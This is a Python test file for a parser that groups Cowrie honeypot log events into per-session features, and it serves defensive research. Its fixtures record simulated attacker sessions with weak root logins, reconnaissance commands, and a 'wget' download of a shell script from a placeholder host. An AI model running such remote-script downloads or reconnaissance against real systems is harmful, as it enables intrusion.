"""Unit and integration tests for Stage 1 Cowrie log parser."""

from __future__ import annotations

import gzip
import json
from pathlib import Path

import pytest

from src.parse_logs import (
    SESSION_COLUMNS,
    main,
    parse_log_files,
)

REPO_ROOT = Path(__file__).resolve().parents[1]
SAMPLE_LOG = REPO_ROOT / "data" / "sample" / "sample_cowrie.jsonl"


def test_parse_sample_cowrie_log_one_row_per_session():
    df, stats = parse_log_files([SAMPLE_LOG])

    assert stats.files_processed == 1
    assert stats.malformed_records == 0
    assert stats.records_missing_session == 0
    assert stats.sessions_parsed == 5
    assert len(df) == 5
    assert list(df.columns) == SESSION_COLUMNS
    assert df["session_id"].is_unique

    by_id = df.set_index("session_id")

    # 1. Brute-forcer session
    bf = by_id.loc["sess_bruteforce_01"]
    assert bf["protocol"] == "ssh"
    assert bf["src_port"] == 54120
    assert bf["num_login_attempts"] == 4
    assert bf["num_login_failed"] == 4
    assert bf["num_login_success"] == 0
    assert bf["failed_login_ratio"] == pytest.approx(1.0)
    assert bf["distinct_usernames"] == 3
    assert bool(bf["login_succeeded"]) is False
    assert bf["num_commands"] == 0
    assert bf["duration_sec"] == pytest.approx(2.1)

    # 2. Scanner session
    sc = by_id.loc["sess_scanner_01"]
    assert sc["num_login_attempts"] == 2
    assert sc["failed_login_ratio"] == pytest.approx(0.5)
    assert bool(sc["login_succeeded"]) is True
    assert sc["num_commands"] == 5
    assert sc["num_distinct_commands"] == 5
    assert sc["mean_inter_command_sec"] == pytest.approx(0.5)
    assert json.loads(sc["commands_json"]) == [
        "uname -a",
        "cat /proc/cpuinfo",
        "lscpu",
        "free -m",
        "id",
    ]

    # 3. Telnet dropper session
    dr = by_id.loc["sess_dropper_01"]
    assert dr["protocol"] == "telnet"
    assert dr["dst_port"] == 2323
    assert dr["num_commands"] == 6
    assert dr["num_file_downloads"] == 1
    assert dr["mean_inter_command_sec"] == pytest.approx(1.0)

    # 4. Manual explorer with repeated command, failed command, and outbound request
    mn = by_id.loc["sess_manual_01"]
    assert mn["num_commands"] == 6
    assert mn["num_distinct_commands"] == 5  # "ls -la" repeated twice
    assert mn["num_failed_commands"] == 1
    assert mn["num_outbound_requests"] == 1
    assert mn["duration_sec"] == pytest.approx(50.0)
    assert mn["mean_inter_command_sec"] == pytest.approx(7.2)

    # 5. Unclosed session without explicit protocol field
    uc = by_id.loc["sess_unclosed_01"]
    assert uc["protocol"] == "ssh"  # inferred from dst_port=22
    assert uc["duration_sec"] == pytest.approx(9.0)  # fallback from timestamps
    assert uc["mean_inter_command_sec"] == pytest.approx(5.0)


def test_parse_gzip_and_malformed_and_missing_session(tmp_path: Path):
    gz_path = tmp_path / "cowrie_day1.json.gz"
    lines = [
        json.dumps(
            {
                "eventid": "cowrie.session.connect",
                "timestamp": "2025-02-02T00:00:00Z",
                "session": "s_gz_1",
                "dst_port": 23,
                "src_ip": "192.0.2.99",
                "src_port": 40000,
            }
        ),
        "{broken json line",
        json.dumps({"eventid": "cowrie.system.start", "timestamp": "2025-02-02T00:00:01Z"}),
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2025-02-02T00:00:05Z",
                "session": "s_gz_1",
                "input": "whoami",
            }
        ),
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2025-02-02T00:00:02Z",
                "session": "s_gz_1",
                "input": "uname -a",
            }
        ),
    ]
    with gzip.open(gz_path, "wt", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")

    df, stats = parse_log_files([tmp_path])
    assert stats.files_processed == 1
    assert stats.malformed_records == 1
    assert stats.records_missing_session == 1
    assert stats.sessions_parsed == 1

    row = df.iloc[0]
    assert row["session_id"] == "s_gz_1"
    assert row["protocol"] == "telnet"  # inferred from dst_port=23
    # Out-of-order timestamps sorted chronologically
    assert json.loads(row["commands_json"]) == ["uname -a", "whoami"]
    assert row["mean_inter_command_sec"] == pytest.approx(3.0)


def test_parse_json_array_format(tmp_path: Path):
    arr_path = tmp_path / "events.json"
    events = [
        {
            "eventid": "cowrie.session.connect",
            "timestamp": "2025-02-03T12:00:00+00:00",
            "session": "s_arr_1",
            "protocol": "ssh",
            "src_ip": "192.0.2.5",
            "src_port": 12345,
            "dst_port": 2222,
        },
        {
            "eventid": "cowrie.login.success",
            "timestamp": "2025-02-03T12:00:01+00:00",
            "session": "s_arr_1",
            "username": "root",
            "password": "pw",
        },
        {
            "eventid": "cowrie.session.closed",
            "timestamp": "2025-02-03T12:00:03+00:00",
            "session": "s_arr_1",
            "duration": 3.0,
        },
    ]
    arr_path.write_text(json.dumps(events), encoding="utf-8")

    df, stats = parse_log_files([arr_path])
    assert stats.sessions_parsed == 1
    assert df.iloc[0]["session_id"] == "s_arr_1"
    assert df.iloc[0]["num_login_success"] == 1
    assert df.iloc[0]["duration_sec"] == pytest.approx(3.0)


def test_cli_end_to_end(tmp_path: Path, capsys):
    out_csv = tmp_path / "sessions.csv"
    exit_code = main([str(SAMPLE_LOG), "--output", str(out_csv)])
    captured = capsys.readouterr()

    assert exit_code == 0
    assert out_csv.exists()
    assert "Parsed 5 sessions" in captured.out


def test_session_spanning_multiple_rotated_files_and_empty_file(tmp_path: Path):
    day1 = tmp_path / "cowrie_2025-02-01.jsonl"
    day2 = tmp_path / "cowrie_2025-02-02.jsonl"
    empty = tmp_path / "cowrie_2025-02-03.jsonl"

    day1.write_text(
        json.dumps(
            {
                "eventid": "cowrie.session.connect",
                "timestamp": "2025-02-01T23:59:58Z",
                "session": "s_midnight",
                "protocol": "ssh",
                "src_ip": "192.0.2.88",
                "src_port": 55555,
                "dst_port": 2222,
            }
        )
        + "\n"
        + json.dumps(
            {
                "eventid": "cowrie.login.success",
                "timestamp": "2025-02-01T23:59:59Z",
                "session": "s_midnight",
                "username": "root",
            }
        )
        + "\n",
        encoding="utf-8",
    )
    day2.write_text(
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2025-02-02T00:00:02Z",
                "session": "s_midnight",
                "input": "id",
            }
        )
        + "\n"
        + json.dumps(
            {
                "eventid": "cowrie.session.closed",
                "timestamp": "2025-02-02T00:00:04Z",
                "session": "s_midnight",
                "duration": 6.0,
            }
        )
        + "\n",
        encoding="utf-8",
    )
    empty.write_text("", encoding="utf-8")

    df, stats = parse_log_files([tmp_path])
    assert stats.files_processed == 3
    assert stats.sessions_parsed == 1
    assert len(df) == 1
    row = df.iloc[0]
    assert row["session_id"] == "s_midnight"
    assert row["num_login_success"] == 1
    assert row["num_commands"] == 1
    assert row["duration_sec"] == pytest.approx(6.0)


def test_parse_cyberlab_session_grouped_format(tmp_path: Path):
    cyberlab_path = tmp_path / "cyberlab_sample.json.gz"
    payload = [
        {
            "abc123def456": [
                {
                    "session_id": "abc123def456",
                    "eventid": "cowrie.session.connect",
                    "timestamp": "2019-05-18T00:01:00.000000Z",
                    "src_ip_identifier": "hash_ip_01",
                    "protocol": "ssh",
                    "src_port": 44100,
                    "sensor": "cowrie-node-1",
                    "message": "New connection: hash_ip_01:44100 (10.0.0.1:2222) [session: abc123def456]",
                },
                {
                    "session_id": "abc123def456",
                    "eventid": "cowrie.client.version",
                    "timestamp": "2019-05-18T00:01:00.100000Z",
                    "ssh_client_version": "b'SSH-2.0-Go'",
                },
                {
                    "session_id": "abc123def456",
                    "eventid": "cowrie.login.success",
                    "timestamp": "2019-05-18T00:01:00.500000Z",
                    "username": "root",
                    "password": "admin",
                },
                {
                    "session_id": "abc123def456",
                    "eventid": "cowrie.command.input",
                    "timestamp": "2019-05-18T00:01:01.000000Z",
                    "message": "CMD: uname -a",
                },
                {
                    "session_id": "abc123def456",
                    "eventid": "cowrie.command.input",
                    "timestamp": "2019-05-18T00:01:02.500000Z",
                    "message": "CMD: wget http://example.invalid/x.sh",
                },
                {
                    "session_id": "abc123def456",
                    "eventid": "cowrie.session.closed",
                    "timestamp": "2019-05-18T00:01:04.000000Z",
                    "duration": 4.0,
                },
            ]
        }
    ]
    with gzip.open(cyberlab_path, "wt", encoding="utf-8") as fh:
        json.dump(payload, fh)

    df, stats = parse_log_files([cyberlab_path])
    assert stats.sessions_parsed == 1
    row = df.iloc[0]
    assert row["session_id"] == "abc123def456"
    assert row["src_ip"] == "hash_ip_01"
    assert row["dst_port"] == 2222
    assert row["client_version"] == "SSH-2.0-Go"
    assert row["num_commands"] == 2
    assert row["mean_inter_command_sec"] == pytest.approx(1.5)
    assert json.loads(row["commands_json"]) == ["uname -a", "wget http://example.invalid/x.sh"]


